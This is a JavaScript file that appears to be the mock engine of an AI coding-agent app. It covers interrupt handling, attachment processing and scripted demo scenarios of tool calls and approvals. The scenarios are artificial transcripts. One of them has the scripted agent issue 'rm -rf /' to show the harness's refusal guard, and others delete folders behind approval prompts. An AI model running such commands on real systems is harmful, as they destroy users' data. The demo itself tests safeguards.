  const said = rec.turn && !LEGACY_QUEUE ? [...rec.steers.filter((w) => !w.author), ...rec.sendNow] : [];
  if (LEGACY_QUEUE && rec.sendNow.length) {
    const mine = rec.steers.filter((w) => !w.author);
    for (const w of mine) rec.steers.splice(rec.steers.indexOf(w), 1);
    rec.followups.unshift(...rec.sendNow.splice(0), ...mine);
    emitQueue(rec);
  }
  if (said.length) {
    rec.steers = rec.steers.filter((w) => w.author);
    rec.sendNow = [];
  }
  unqueueChild(rec.info.id); // a subagent still waiting for a slot never starts
  abortTurn(rec, { next: said.length > 0 });
  if (said.length) {
    for (const x of said.slice(0, -1)) if (!x.given) addEntry(rec, { kind: 'user', content: x.content, client_id: x.client_id });
    const last = said.at(-1);
    beginTurn(rec, last.content, last);
    emitQueue(rec);
  }
  // engine/subagents.rs: a helper stopped before its first step isn't left looking queued.
  if (rec.info.kind === 'subagent' && rec.info.steps === 0 && rec.info.status === 'idle') setStatus(rec, 'interrupted');
  if (all) {
    stopBackground(rec);
    stopBotHandoffs(rec);
    setBackgroundJobs(rec, 0);
    for (const child of state.sessions.values()) {
      if (child.info.parent_id === rec.info.id && child.info.kind === 'subagent') setBackgroundJobs(child, 0);
    }
  }
  return null;
}
/** "Send now" (engine interrupt()): stop the running turn (or compaction); what was sent starts the next turn. */
function interrupt(rec, w) {
  const busy = rec.turn || rec.compactTimer || rec.info.status === 'compacting';
  if (!busy) return beginTurn(rec, w.content, w);
  if (rec.info.parent_id) { // a subagent's turns belong to its parent: it is steered
    rec.steers.push(w);
    return emitQueue(rec);
  }
  if (!LEGACY_QUEUE && (rec.approvals.length || rec.turn?.foregroundHelpers ||
      [...state.sessions.values()].some(c => c.info.parent_id === rec.info.id && c.info.parent_call &&
        ['running', 'awaiting_approval'].includes(c.info.status)))) {
    rec.followups.push(w);
    return emitQueue(rec);
  }
  rec.sendNow.push(w);
  emitQueue(rec);
  rec.sendNowTimer ??= later(STOP_PAUSE, () => {
    rec.sendNowTimer = null;
    if (state.sessions.get(rec.info.id) === rec) handOff(rec);
  });
}
/** The turn stopped for what was sent now (or ended meanwhile): the next one starts with it, the chat still busy. */
function handOff(rec) {
  const first = rec.sendNow.splice(0);
  if (!first.length) return; // withdrawn, or a Stop started the next turn with it
  if (rec.compactTimer) { clearTimeout(rec.compactTimer); rec.compactTimer = null; }
  if (rec.turn) abortTurn(rec, { handoff: true });
  for (const x of first.slice(0, -1)) addEntry(rec, { kind: 'user', content: x.content, client_id: x.client_id });
  const last = first.at(-1);
  beginTurn(rec, last.content, last);
  emitQueue(rec);
}

// ─── attachments (engine attach()) ──────────────────────────────────────────
const MAX_FILE = 25 << 20, MAX_INLINE = 64 << 10, MAX_FILES = 10;
const IMAGE_MIMES = new Set(['image/png', 'image/jpeg', 'image/gif', 'image/webp']);
const UPLOAD_DIR = `${HOME}/.cache/tessera/uploads`;
/** core::util::human_bytes: "512 B", "1.2 KB", "3.4 MB" (one decimal, ties to even like Rust's `{:.1}`). */
function humanBytes(n) {
  const units = ['B', 'KB', 'MB', 'GB'];
  let v = n, u = 0;
  while (v >= 1024 && u < units.length - 1) { v /= 1024; u++; }
  if (u === 0) return `${n} B`;
  const x = v * 10;
  let r = Math.round(x);
  if (x - Math.floor(x) === 0.5 && r % 2) r -= 1;
  return `${(r / 10).toFixed(1)} ${units[u]}`;
}
/** The file name part, without control characters, at most 120 characters ("file" when nothing is left). */
function attachmentName(raw) {
  const base = String(raw ?? '').split(/[/\\]/).pop() ?? '';
  const name = [...base].filter((c) => !/\p{Cc}/u.test(c)).slice(0, 120).join('');
  return !name.trim() || name === '.' || name === '..' ? 'file' : name.trim();
}
const utf8 = new TextDecoder('utf-8', { fatal: true, ignoreBOM: true });
/**
 * `send`'s attachments → content parts appended after the user's own: images stay images, other files are
 * "saved" under ~/.cache/tessera/uploads/<session>/ (text ≤ 64 KB is inlined too). Private chats keep
 * everything in memory: text (≤ 256 KB) and images only. Throws bad_request like the engine.
 */
const queueFileSizes = new WeakMap();
const queueFileSize = ([c]) => queueFileSizes.get(c) ?? (c.type === 'image' ? Buffer.from(c.data, 'base64').length : MAX_FILE);
function attach(rec, content, files, kept = []) {
  if (kept.length + files.length > MAX_FILES) throw badRequest('attach at most 10 files at a time');
  const sid = rec.info.id;
  const priv = rec.info.private;
  const saved = new Set(state.uploads.get(sid) ?? []);
  const parts = [];
  let total = kept.reduce((sum, file) => sum + queueFileSize(file), 0);
  for (const f of files) {
    const name = attachmentName(f?.name);
    const data = String(f?.data ?? '').trim();
    if (data.length % 4 || !/^[A-Za-z0-9+/]*={0,2}$/.test(data)) throw badRequest(`${name}: not valid base64`);
    const bytes = Buffer.from(data, 'base64');
    total += bytes.length;
    if (bytes.length > MAX_FILE || total > 2 * MAX_FILE) throw badRequest(`${name} is too large (25 MB per file, 50 MB per message)`);
    const mime = String(f?.mime ?? '').split(';')[0].trim().toLowerCase();
    if (IMAGE_MIMES.has(mime)) {
      parts.push({ type: 'image', mime, data: String(f.data) });
      if (priv) continue;
    }
    let text = null;
    try { text = utf8.decode(bytes); } catch { /* not UTF-8: binary */ }
    if (text?.includes('\0')) text = null;
    const size = humanBytes(bytes.length);
    if (priv) {
      if (text == null || bytes.length > 4 * MAX_INLINE) {
        throw badRequest(`${name}: private chats can take text files and images only, because nothing from them is written to disk`);
      }
      parts.push({ type: 'text', text: `[Attached file: ${name} · ${size}]\n\`\`\`\n${text}\n\`\`\`` });
      queueFileSizes.set(parts.at(-1), bytes.length);
      continue;
    }
    let file = name;
    for (let n = 1; saved.has(file); n++) {
      const dot = name.lastIndexOf('.');
      file = dot >= 0 ? `${name.slice(0, dot)} (${n})${name.slice(dot)}` : `${name} (${n})`;
    }
    saved.add(file);
    let note = `[Attached ${IMAGE_MIMES.has(mime) ? 'image' : 'file'}: ${name} · ${size} · saved at ${UPLOAD_DIR}/${sid}/${file}]`;
    if (IMAGE_MIMES.has(mime)) { /* The image part is already included. */ }
    else if (text != null && bytes.length <= MAX_INLINE) note += `\n\`\`\`\n${text}\n\`\`\``;
    else if (text != null) note += '\n(Large text file: read it with the `read` tool.)';
    else note += '\n(Binary file: use tools that understand it, e.g. `pdftotext` for PDFs.)';
    parts.push({ type: 'text', text: note });
    queueFileSizes.set(parts.at(-1), bytes.length);
    // It can be saved again, on this device or another.
    shareFile({ session_id: sid, source: 'upload', name, ...(mime ? { mime } : {}), data: String(f.data), path: `${UPLOAD_DIR}/${sid}/${file}` });
  }
  if (!priv) state.uploads.set(sid, saved);
  content.push(...parts);
}
/** The attachments described by `[Attached file: …]` parts: { name, size, path?, kind: text|large|binary, lines }. */
function attachmentsIn(parts) {
  return (parts || []).filter((p) => p?.type === 'text' && ATTACHED_RE.test(p.text)).map((p) => {
    const [head, ...rest] = p.text.split('\n');
    const m = head.match(/^\[Attached file: (.+?) · (\d+ B|\d+\.\d [KMG]B)(?: · saved at (.+))?\]$/) ?? [];
    const body = rest.join('\n');
    const kind = body.startsWith('```') ? 'text' : body.startsWith('(Large') ? 'large' : 'binary';
    return { name: m[1] ?? 'file', size: m[2] ?? '', ...(m[3] ? { path: m[3] } : {}), kind, lines: kind === 'text' ? body.split('\n').length - 2 : 0 };
  });
}
const lastUserContent = (rec) => rec.entries.findLast((e) => e.kind === 'user' && !e.author)?.content ?? [];
/** How an answer acknowledges what came with the message (files by name, images by count), or null. */
function attachmentAck(content) {
  const files = attachmentsIn(content);
  const images = content.filter((p) => p?.type === 'image').length;
  const count = files.length + images;
  if (!count) return null;
  const lines = files.map((f) => `- **${f.name}** (${f.size}): ${
    f.kind === 'text' ? `text, ${f.lines} line${f.lines === 1 ? '' : 's'}; I've read it`
      : f.kind === 'large' ? `a large text file, saved at \`${f.path}\`; I'll go through it with \`read\``
        : `binary, saved at \`${f.path}\`; I'll need a tool that understands the format`}`);
  if (images) lines.push(`- ${images === 1 ? 'an image' : `${images} images`}, which I can see`);
  const names = files.map((f) => `"${f.name}"`);
  if (images) names.push(images === 1 ? 'an image' : `${images} images`);
  return {
    count,
    text: `Got ${count === 1 ? 'your attachment' : `your ${count} attachments`}:\n\n${lines.join('\n')}`,
    thinking: `They attached ${names.join(', ')}. Acknowledge ${count === 1 ? 'it' : 'them'} by name before answering.`,
  };
}

// ─── scenarios ──────────────────────────────────────────────────────────────
function toChunks(output) {
  if (!output) return [];
  const lines = output.split('\n');
  return lines.map((l, i) => [
    l + (i < lines.length - 1 ? '\n' : ''),
    /^\s*(Compiling|Fetching|Updating|Scanning|==>)/.test(l) ? randInt(250, 380) : /^\s*(Finished|Running|Doc-tests)/.test(l) ? 200 : randInt(25, 60),
  ]);
}
const bashCall = (command, output, { exit = 0, approval, description } = {}) => ({
  name: 'bash', args: { command, description }, approval,
  exec: { chunks: toChunks(output), duration: 600, is_error: exit !== 0, details: { exit_code: exit }, text: output || '(no output)' },
});

async function scenarioDemo(t) {
  const plan = [
    { text: 'Baseline: cargo test --workspace', status: 'in_progress' },
    { text: 'Switch src/main.rs to #[tokio::main] + anyhow', status: 'pending' },
    { text: 'Clear stale rust-analyzer artifacts', status: 'pending' },
    { text: 'Summarize the change with evidence', status: 'pending' },
  ];
  const goal = 'Tidy the CLI entry point and prove the workspace still passes its tests';
  await t.step({
    thinking: 'The user wants the full walkthrough. Register a task first so the plan is visible in the ledger, then take a baseline from the test suite before changing anything. The change itself: src/main.rs builds a Tokio runtime by hand and maps errors to ExitCode manually; #[tokio::main] plus anyhow is shorter and keeps error context. Clearing the rust-analyzer cache afterwards deletes a folder, so that will need approval.',
    text: "I'll track this as a task so progress is visible, then start with a baseline test run.",
    calls: [{
      name: 'task', args: { goal, plan },
      exec: {
        duration: 300, text: 'Task ledger updated: goal set, 4 plan items.',
        effect: (rec) => {
          rec.info.task = {
            ...emptyLedger(), goal, plan: clone(plan), updated_at: Date.now(),
            constraints: ['Do not change CLI flags or exit codes users rely on'],
            done_criteria: ['cargo test --workspace passes after the change', 'tessera --help output is unchanged'],
          };
          emitSession(rec);
        },
      },
    }],
  });
  await t.step({
    thinking: 'Ledger is set. Baseline next: run the whole workspace, so any later failure is clearly caused by my change.',
    text: 'Baseline first:',
    calls: [bashCall('cargo test --workspace', WORKSPACE_TEST_OUTPUT)],
  });
  await t.step({
    thinking: '21 passed, 0 failed. Now the edit. old_string must match exactly once; nearly every line changes, so replace the whole file body.',
    text: 'All 21 tests pass, so we have a clean baseline. Now the actual change: `src/main.rs` builds the Tokio runtime by hand and maps every error to `ExitCode`; `#[tokio::main]` with `anyhow` does the same in half the lines and keeps error context.',
    calls: [{ name: 'edit', args: { path: 'src/main.rs', old_string: MAIN_OLD, new_string: MAIN_NEW }, exec: { duration: 500, text: 'Edited src/main.rs: 1 replacement (+6 −17)', details: { diff: MAIN_DIFF } } }],
  });
  const [rm] = await t.step({
    thinking: 'Edit applied cleanly. The rust-analyzer cache still holds artifacts for the old entry point. Removing it is safe (it is built again) but it is a folder outside the project, so it goes through approval.',
    text: 'Edit applied. The rust-analyzer cache still holds artifacts for the old entry point, which can confuse rust-analyzer, so I\'ll clear it. This deletes files, so it needs your approval.',
    calls: [bashCall('rm -rf ~/.cache/rust-analyzer', '', { approval: { summary: 'rm -rf ~/.cache/rust-analyzer', reason: 'Deletes the folder ~/.cache/rust-analyzer (312 files, 1.4 GB)', more: "What is deleted this way can't be brought back.", covers: 'deleting folders outside this project', short: 'deletes outside the project' } })],
  });
  await t.step({
    thinking: rm.denied ? 'The cleanup was denied. It was optional, so summarize and note that it was skipped.' : 'Cleanup approved and done. Summarize: what changed, the evidence, and a sensible next step.',
    text: demoFinal(rm.denied),
  });
}
/**
 * "work log": a long working turn, as a real research turn reads: a note before each run of steps,
 * a status report half way (words with no step after them), more notes, then a long wait.
 * `WORKLOG_WAIT` ms (default 45 s) is how long the last step runs.
 */
async function scenarioWorklog(t) {
  const pace = { chunk: [18, 44], delay: [5, 11] };
  const read = (path) => ({ name: 'read', args: { path }, exec: { duration: path === 'docs/DECISIONS.md' && Number(process.env.WORKLOG_PLAN) || 90, text: numbered(WS_SRC, 12) } });
  const sh = (command, output = 'ok') => { const c = bashCall(command, output); return { ...c, exec: { ...c.exec, chunks: undefined, duration: 110 } }; };
  const goal = 'Pick the three dependencies to upgrade first, with evidence for each';
  const plan = [
    { text: 'Collect the criteria from earlier chats', status: 'in_progress' },
    { text: 'Audit every crate against the advisory list', status: 'pending' },
    { text: 'Check the changelogs of the candidates', status: 'pending' },
    { text: 'Rank them and write the upgrade order', status: 'pending' },
  ];
  // The plan moves on as the work does (1-based `index`, as the `task` tool takes it).
  const tick = (...updates) => ({ name: 'task', args: { update: updates.map(([index, status]) => ({ index, status })) }, exec: { duration: 90, text: 'Task ledger updated.', effect: (rec) => {
    for (const [index, status] of updates) rec.info.task.plan[index - 1].status = status;
    rec.info.task.updated_at = Date.now();
    emitSession(rec);
  } } });
  await t.step({
    pace, text: 'Pulling the criteria from your earlier chats first.',
    calls: [{ name: 'task', args: { goal, plan }, exec: { duration: 120, text: 'Task ledger updated: goal set, 4 plan items.', effect: (rec) => {
      rec.info.task = { ...emptyLedger(), goal, plan: clone(plan), updated_at: Date.now(), done_criteria: ['Each pick names the advisory or changelog entry behind it'] };
      emitSession(rec);
    } } }, read('docs/DECISIONS.md')],
  });
  await t.step({ pace, text: 'Criteria found: security fixes first, then anything that blocks the next compiler. Listing what the workspace depends on.', calls: [tick([1, 'done'], [2, 'in_progress']), sh('cargo tree --workspace --depth 1'), sh('cargo metadata --format-version 1 | wc -c')] });
  await t.step({ pace, text: 'There are 212 crates. Checking each against the advisory list would take a while by hand, so I am writing a small checker.', calls: [{ name: 'write', args: { path: 'tools/audit.py', content: 'print("audit")\n' }, exec: { duration: 120, text: 'Wrote tools/audit.py (1 line)' } }] });
  await t.step({ pace, text: 'The checker reads the lock file correctly. Fetching the advisory list.', calls: [{ name: 'web_fetch', args: { url: 'https://advisories.example/list.json' }, exec: { duration: 160, text: '{"advisories": 41}' } }] });
  await t.step({ pace, text: 'Checker works (first test run done). Now pinning the exact versions in use.', calls: [read('Cargo.lock'), read('Cargo.toml'), read('crates/core/Cargo.toml')] });
  await t.step({ pace, calls: [sh('python3 tools/audit.py --crate core'), sh('python3 tools/audit.py --crate server'), sh('python3 tools/audit.py --crate proto'), sh('python3 tools/audit.py --crate secure')] });
  await t.step({ pace, calls: [sh('python3 tools/audit.py --crate client'), sh('python3 tools/audit.py --crate cli'), sh('python3 tools/audit.py --all --json > audit.json'), sh('wc -l audit.json')] });
  await t.step({ pace, text: 'The audit output is correct for the core crate. Grabbing the changelogs of the two known candidates while the rest finishes.', calls: [read('audit.json'), sh('python3 tools/audit.py --changelog tokio')] });
  await t.step({ pace, text: 'All five checks are still running. Meanwhile I am building the overview table for the final report.', calls: [{ name: 'edit', args: { path: 'tools/audit.py', old_string: 'print("audit")', new_string: 'print("audit table")' }, exec: { duration: Number(process.env.WORKLOG_EDIT) || 120, text: 'Edited tools/audit.py: 1 replacement (+1 −1)' } }] });
  // A capture can hold the turn here, with only notes in view.
  if (process.env.WORKLOG_HOLD) await t.sleep(Number(process.env.WORKLOG_HOLD));
  await t.step({
    pace, text: md`
Status so far:

- **Criteria pulled from past chats:** security fixes first, then compiler blockers, then anything two major versions behind.
- **New problem:** the advisory list has no entry for the HTTP client, so the "likely affected" call from last week was probably wrong. It is being rechecked version by version.
- **Running now:** four checks pull today's versions, licences and changelogs. One covers the server crates, one the apps, one the build tools, and one does a wide sweep for unmaintained crates.
- **Built:** a checker that scores every crate from the lock file. The core crate is done. Its direct dependencies are clean, but two build tools are a major version behind.

I'll post the ranked list when the reports are in, with the evidence for each pick and the order to upgrade in.`,
  });
  await t.step({ pace, text: 'Three of the four checks are back. Reading their reports.', calls: [tick([2, 'done'], [3, 'in_progress']), read('reports/server.md'), read('reports/apps.md')] });
  await t.step({ pace, text: 'The registry hit its rate limit, so no version is verified yet. The sweep found two strong leads (an unmaintained archive crate and a logging crate with a fix one release ahead). I am switching to a faster screen that uses the offline index.', calls: [sh('python3 tools/audit.py --offline --all')] });
  // A short note after a long one (what a capture of the swap needs).
  if (process.env.WORKLOG_TAIL) await t.step({ pace: { text: 40, think: 40 }, text: 'The offline index is ready.', calls: [sh('python3 tools/audit.py --offline --verify')] });
  await t.step({ pace, calls: [{ name: 'job', args: { action: 'wait', id: 'job-7k2m', timeout: 600 }, exec: { duration: Number(process.env.WORKLOG_WAIT) || 45_000, text: 'job-7k2m exited with 0' } }] });
  await t.step({ pace, calls: [tick([3, 'done'], [4, 'in_progress'])] });
  await t.step({ pace, calls: [{ ...tick([3, 'done'], [4, 'done']), exec: { duration: 90, text: 'Task ledger updated.', effect: (rec) => {
    for (const p of rec.info.task.plan) p.status = 'done';
    rec.info.task.criteria = [{ status: 'met', evidence: 'audit.json names the advisory or changelog entry for each of the three picks.' }];
    rec.info.task.updated_at = Date.now();
    emitSession(rec);
  } } }] });
  await t.step({
    pace: process.env.WORKLOG_STREAM ? { chunk: [12, 15], delay: [125, 155] } : pace, thinking: 'Everything is in. Rank by the criteria and give the evidence.',
    text: md`
Upgrade these three first:

1. **The archive crate.** It is unmaintained and has an open advisory for path handling. The maintained fork is a drop-in replacement.
2. **The logging crate.** The fix for the format-string panic is one release ahead of what the workspace pins.
3. **The build tool for bindings.** It is a major version behind and blocks the next compiler.

Everything else is current or has no fix available yet. The full table is in \`audit.json\`.`,
  });
}
/**
 * "task list": a Claude Code style turn. Each step is made with `TaskCreate` and moved by id with
 * `TaskUpdate`; the ids go on from an earlier list, as Claude Code's do, so they are never the step's
 * place in the plan. "…with the answer before the last tick": the answer shares its message with the
 * last update and a short closing line follows; "…and nothing after": nothing follows it at all.
 */
async function scenarioTaskList(t, text) {
  const pace = { chunk: [18, 44], delay: [5, 11] };
  const subjects = ['Read the release notes', 'Update the version numbers', 'Run the release checks'];
  const first = 4;
  const ledger = (rec, change) => {
    rec.info.task = { ...(rec.info.task ?? emptyLedger()), updated_at: Date.now() };
    change(rec.info.task.plan = clone(rec.info.task.plan ?? []));
    emitSession(rec);
  };
  const create = (subject, i) => ({ name: 'TaskCreate', args: { subject, description: `${subject} for 0.3.0`, activeForm: subject }, exec: { duration: 60, text: `Task #${first + i} created successfully: ${subject}`,
    effect: (rec) => ledger(rec, (plan) => plan.push({ text: subject, status: 'pending' })) } });
  const set = (i, status) => ({ name: 'TaskUpdate', args: { taskId: String(first + i), status }, exec: { duration: 60, text: `Updated task #${first + i} status`,
    effect: (rec) => ledger(rec, (plan) => { const p = plan.find((x) => x.text === subjects[i]); if (p) p.status = status === 'completed' ? 'done' : status; }) } });
  const sh = (command, duration = 110) => ({ name: 'Bash', args: { command }, exec: { duration, text: 'ok', details: { exit_code: 0 } } });
  const answer = md`
The release is ready to tag:

1. **Release notes.** Two breaking changes are listed, and both old names are gone from the code.
2. **Version numbers.** The workspace manifest and the app both say 0.3.0.
3. **Checks.** The whole workspace passes, 214 tests in 41 seconds.

Nothing is pushed yet. Say the word and I will tag it.`;
  await t.step({ pace, text: 'Three things to do for the release. Setting up the list.', calls: subjects.map(create) });
  await t.step({ pace, calls: [set(0, 'in_progress'), { name: 'Read', args: { file_path: 'CHANGELOG.md' }, exec: { duration: 90, text: numbered(WS_SRC, 12) } }] });
  await t.step({ pace, text: 'The notes list two breaking changes. Checking where the old names are still used.', calls: [sh('rg -n "old_name" crates'), sh('rg -n "legacy_mode" crates apps')] });
  await t.step({ pace, calls: [set(0, 'completed'), set(1, 'in_progress'), { name: 'Edit', args: { file_path: 'Cargo.toml', old_string: 'version = "0.2.0"', new_string: 'version = "0.3.0"' }, exec: { duration: 120, text: 'Edited Cargo.toml: 1 replacement (+1 −1)' } }] });
  await t.step({ pace, text: md`
Status so far:

- **Release notes:** read. Both breaking changes are already out of the code.
- **Version numbers:** the workspace manifest is done, the app is next.` });
  await t.step({ pace, text: 'The manifest says 0.3.0. Same change for the app.', calls: [{ name: 'Edit', args: { file_path: 'apps/tessera/package.json', old_string: '"version": "0.2.0"', new_string: '"version": "0.3.0"' }, exec: { duration: 120, text: 'Edited package.json: 1 replacement (+1 −1)' } }, set(1, 'completed')] });
  await t.step({ pace, calls: [set(2, 'in_progress'), sh('cargo test --workspace', Number(process.env.WORKLOG_WAIT) || 1500)] });
  if (/answer before the last tick|nothing after/i.test(text)) {
    await t.step({ pace, text: answer, calls: [set(2, 'completed')] });
    await t.step(/nothing after/i.test(text) ? {} : { pace, text: 'All three tasks are done.' });
    return;
  }
  await t.step({ pace, calls: [set(2, 'completed')] });
  await t.step({ pace, text: answer });
}
/** "report as you go": a turn without a plan that says something for the person half way, then works on. */
async function scenarioReports(t) {
  const pace = { chunk: [18, 44], delay: [5, 11] };
  const sh = (command, duration = 300) => ({ name: 'bash', args: { command }, exec: { duration, text: 'ok', details: { exit_code: 0 } } });
  await t.step({ pace, text: 'Starting with the three quick checks.', calls: [sh('make lint'), sh('make fmt-check'), sh('make licences')] });
  await t.step({ pace, text: md`
The first three checks passed:

- **Lint:** no warnings.
- **Format:** nothing to change.
- **Licences:** every dependency is on the allowed list.

Two slower ones are left.` });
  await t.step({ pace, text: 'Now the slow ones.', calls: [sh('make test', Number(process.env.WORKLOG_WAIT) || 1200), sh('make e2e', 600)] });
  await t.step({ pace, text: md`
All five checks passed. The two slow ones took 38 seconds together, and nothing needed a second try.

You can merge when you are ready.` });
}
async function scenarioBash(t, text) {
  const build = /\bbuild/i.test(text) && !/\btest/i.test(text);
  await t.step({
    thinking: build ? 'A release build is the quickest way to answer this. Report time, size and any warnings.' : "Run the server crate's tests and report what they cover, not just the pass count.",
    text: build ? 'Building a release binary.' : "I'll run the server crate's tests.",
    calls: [bashCall(build ? 'cargo build --release' : 'cargo test -p tessera-server', build ? BUILD_OUTPUT : SERVER_TEST_OUTPUT)],
  });
  await t.step({ thinking: 'Clean run. Summarize briefly and suggest one useful follow-up.', text: build ? BUILD_ANSWER : TEST_ANSWER });
}
async function scenarioEdit(t) {
  await t.step({
    thinking: 'Symptom points at the WebSocket event loop in the server. Read it before touching anything.',
    text: 'Let me look at the event loop in the WebSocket handler first.',
    calls: [{ name: 'read', args: { path: 'crates/server/src/ws.rs' }, exec: { duration: 350, text: numbered(WS_SRC, 44) } }],
  });
  await t.step({
    thinking: 'Found it: `let event = event?;` turns RecvError::Lagged into a fatal error and drops the socket. Lagged should be a resync hint; only Closed should end the loop.',
    text: "Found it: `event?` turns a lagged receiver into a fatal error, so slow clients get disconnected. Lag should just tell the client to resync; only `Closed` should end the loop.",
    calls: [{ name: 'edit', args: { path: 'crates/server/src/ws.rs', old_string: WS_OLD, new_string: WS_NEW }, exec: { duration: 450, text: 'Edited crates/server/src/ws.rs: 1 replacement (+11 −4)', details: { diff: WS_DIFF } } }],
  });
  await t.step({ thinking: 'Explain the bug and the change; offer to run tests and add a regression test.', text: EDIT_ANSWER });
}
async function scenarioApproval(t, text) {
  // tools/parts.rs says_where, tools/policy.rs only_reads
  if (/look through/i.test(text)) {
    const cmd = 'pwd; ls -la; echo ---; find . -maxdepth 3 -type f | head -n 200; echo ---; cat server.log 2>/dev/null | head -n 100';
    const [r] = await t.step({ text: "First I'll check what's here.", calls: [bashCall(cmd, '/home/user', { description: "Check what's here", approval: { summary: cmd,
      reason: 'Looks through everything in your home folder. Changes nothing.', more: 'Passwords or keys may be among them. The agent sees what the command prints.', covers: 'reading exactly the same again', short: 'the same again' } })] });
    return t.step({ text: r.denied ? 'Understood: I left your files alone.' : 'Nothing to build here yet.' });
  }
  const deploy = /\bdeploy/i.test(text);
  const cmd = deploy ? './scripts/deploy.sh staging' : 'rm -rf previews drafts';
  const [r] = await t.step({
    thinking: deploy ? 'Deploying runs a script with network access against a shared environment. Ask first.' : 'Two folders of old pictures. Nothing makes them again, so this needs approval.',
    text: deploy ? "I'll deploy to staging. This needs your approval since it talks to a shared server." : "I'll remove the old previews and drafts.",
    calls: [bashCall(cmd, deploy ? DEPLOY_OUTPUT : '', { approval: { summary: cmd,
      ...(deploy ? { reason: 'Runs code from your project', more: "What that code does can't be told from the command.", covers: 'every command that runs code from this project', short: 'project code' }
        : { reason: 'Deletes 2 folders: previews and drafts (14 files, 2.1 MB)', more: "What is deleted this way can't be brought back.", covers: 'deleting folders in this project', short: 'project folder deletes' }) } })],
  });
  await t.step({ thinking: r.denied ? 'Denied. Respect it and offer a gentler alternative.' : 'Done. Report the outcome and how to undo it.', text: approvalAnswer(deploy, r.denied) });
}
/** engine/claude_code/folder.rs: what the chat's folder brings for Claude Code, asked about before anything starts there. */
const FOLDER_STARTS = `After every edit:
  npx prettier --write .
When Claude Code starts:
  sh .claude/hooks/prepare.sh
MCP server “tickets”:
  npx -y @example/tickets-mcp --project garden-planner`;
async function scenarioFolderSetup(t, text, rec) {
  const changed = /changed/i.test(text);
  const request = { id: `apr_${hex(6)}`, call_id: '', tool: 'folder_setup', arguments: {}, once: true, folder: rec.info.cwd,
    summary: `Use this folder's ${changed ? 'changed' : 'own'} Claude Code setup?\n${FOLDER_STARTS}`,
    reason: changed ? 'It changed since you last answered. It would run without asking.' : 'It comes with the folder and would run without asking.',
    more: `${rec.info.cwd}/.claude/settings.json\n${rec.info.cwd}/.mcp.json` };
  approvalBorn.set(request, Date.now());
  rec.approvals.push(request);
  broadcast({ type: 'approval_requested', session_id: t.sid, request });
  setStatus(rec, 'awaiting_approval');
  const decision = await t.waitApproval(request.id);
  if (rec.approvals.includes(request)) {
    rec.approvals = rec.approvals.filter((a) => a !== request);
    broadcast({ type: 'approval_resolved', session_id: t.sid, request_id: request.id, decision: 'deny' });
    setStatus(rec, 'running');
  } else rec.folderSetup = decision === 'allow';
  await t.step({ text: rec.folderSetup ? "The folder's own setup is in use." : "I work here without the folder's own setup." });
}
/** "Remind me every day at 8 to water the plants": a plain reminder (tools/meta.rs `schedule` with `message`); "…look up…" is work for an agent. */
async function scenarioRemind(t, text, rec) {
  const work = /look up/i.test(text), name = work ? 'Frost check' : 'Water the plants', words = work ? 'Look up tonight’s frost and tell me.' : name;
  const args = { action: 'create', name, schedule: '0 8 * * *', ...(work ? { prompt: words, unattended: true } : { message: words }) };
  const [made] = await t.step({ calls: [{ name: 'schedule', args, approval: { always: true, summary: `create schedule: ${name}`, reason: work ? 'An AI does it each time, and may change files and run commands without asking you' : '', covers: 'every change to scheduled work', short: 'schedule changes' }, exec: { run: async () => {
    const job = handlers.save_job({ job: { id: '', name, schedule: args.schedule, prompt: words, cwd: rec.info.cwd, enabled: true, permission: 'default', ...(work ? {} : { reminder: true }) } });
    return { text: `Saved job ${job.id} "${job.name}"`, details: { job: { id: job.id, name: job.name, schedule: job.schedule } } };
  } } }] });
  await t.step({ text: made.denied ? 'Fine, nothing is set up.' : work ? 'I look every morning at 8.' : 'I’ll remind you every day at 8:00 AM.' });
}
async function scenarioError(t) {
  await t.step({
    thinking: 'Reproduce the failure first; the test output will say more than guessing.',
    text: 'Running the core tests to see the failure.',
    calls: [bashCall('cargo test -p tessera-core', FAIL_OUTPUT, { exit: 101 })],
  });
  await t.step({
    thinking: 'since_seq_returns_tail: expected [5, 6], got [4, 5, 6]. The query is inclusive (>=) where the protocol says strictly after. Explain, show the one-character fix, ask before applying.',
    text: ERROR_ANSWER,
  });
}
async function scenarioLong(t) {
  await t.step({
    thinking: 'They want the long form. Structure it: data model, sequence numbers, server guarantees, backpressure, reconnect policy, approvals, restarts, testing, then a summary. Include code for both sides and a failure table.',
    text: LONG_ANSWER,
  });
}
async function scenarioDefault(t, text, rec) {
  const ack = attachmentAck(lastUserContent(rec)); // attached files are named before the answer
  if (ack && !text.trim()) {
    await t.step({ thinking: ack.thinking, text: `${ack.text}\n\nWhat would you like me to do with ${ack.count === 1 ? 'it' : 'them'}?` });
    return;
  }
  const bot = sessionBot(rec);
  if (bot) { // bot chats and duties answer in the bot's voice
    const r = botChatReply(bot, text);
    if (ack) r.text = `${ack.text}\n\n${r.text}`;
    return speak(t, r);
  }
  await t.step({ thinking: [ack?.thinking, defaultThinking(text, rec)].filter(Boolean).join(' '), text: [ack?.text, defaultAnswer(text, rec)].filter(Boolean).join('\n\n') });
}
async function scenarioNuke(t) {
  const [r] = await t.step({
    thinking: 'They asked to nuke everything. Taken literally that is `rm -rf /`. The harness refuses catastrophic commands in every permission mode, so this demonstrates the guard rather than doing any damage.',
    text: 'Taking that literally: wiping the filesystem.',
    calls: [bashCall('rm -rf /', '')],
  });
  await t.step({
    thinking: r.refused ? 'Refused by the harness, as it should be. Explain what is blocked and why, and offer a scoped alternative.' : 'The command did not run. Explain and offer a scoped alternative.',
    text: NUKE_ANSWER,
  });
}
const FOLLOW_SRC = md`
export function followTail(scroller: HTMLElement, content: HTMLElement) {
  let pinned = true;
  const snap = () => { if (pinned) scroller.scrollTop = scroller.scrollHeight; };
  const ro = new ResizeObserver(snap);
  ro.observe(content);
  ro.observe(scroller);
  scroller.addEventListener("scroll", () => {
    pinned = scroller.scrollHeight - scroller.scrollTop - scroller.clientHeight < 24;
  }, { passive: true });
  return () => ro.disconnect();
}`;
/**
 * "stream": a long, realistically paced reply in three steps (thinking → a tool with live output → a quick
 * read → a long answer), so a steer typed during the first step visibly waits in the queue.
 */
async function scenarioStream(t) {
  const pace = { think: 110, text: 190 };
  await t.step({
    pace,
    thinking: STREAM_THINKING,
    text: "I'll get a baseline from the test suite first, then walk through how streaming stays smooth end to end.",
    calls: [bashCall('cargo test --workspace', [...WORKSPACE_TEST_OUTPUT.split('\n'), ...WORKSPACE_TEST_OUTPUT.split('\n')].join('\n'))],
  });
  await t.step({
    pace,
    thinking: 'Tests pass. Before writing it up, check how the transcript follows the tail, so the explanation matches the code.',
    text: 'All green. One quick look at how the transcript follows the tail, so the explanation matches the code.',
